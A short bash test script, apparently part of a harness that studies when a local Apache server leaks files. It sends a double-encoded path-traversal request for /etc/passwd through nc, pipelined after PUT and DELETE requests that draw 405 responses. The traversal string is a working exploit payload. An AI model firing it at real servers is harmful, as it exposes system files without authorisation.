#!/bin/bash
set -u
DIR=test_fp
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

TARGET="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"

# fp_case <name> <builder...> — runs the raw request stream and asserts the
# conservative no-leak expectation. Every case here documents a prediction that
# is WRONG: Apache leaks where a reasonable analyst would expect no leak
# (false positive). These intentionally FAIL the assertion.
fp_case() {
    local name="$1"; shift
    local log="$DIR/$name.log"
    { "$@"; } | tee "$DIR/$name.req" | nc localhost "$PORT" > "$log" 2>&1
    check "$name" "$log" no
}

echo "== 1. Surprise leak: PUT 405 does not close the connection, traversal leaks =="
fp_put() {
    printf 'PUT / HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: 0\r\nConnection: keep-alive\r\n\r\n' "$PORT"
    printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: close\r\n\r\n' "$TARGET" "$PORT"
}
fp_case fp1_put_405_keeps_pipeline fp_put

echo "== 2. Surprise leak: DELETE 405 does not close the connection, traversal leaks =="
fp_del() {
    printf 'DELETE / HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: 0\r\nConnection: keep-alive\r\n\r\n' "$PORT"
    printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: close\r\n\r\n' "$TARGET" "$PORT"
}
fp_case fp2_delete_405_keeps_pipeline fp_del

finish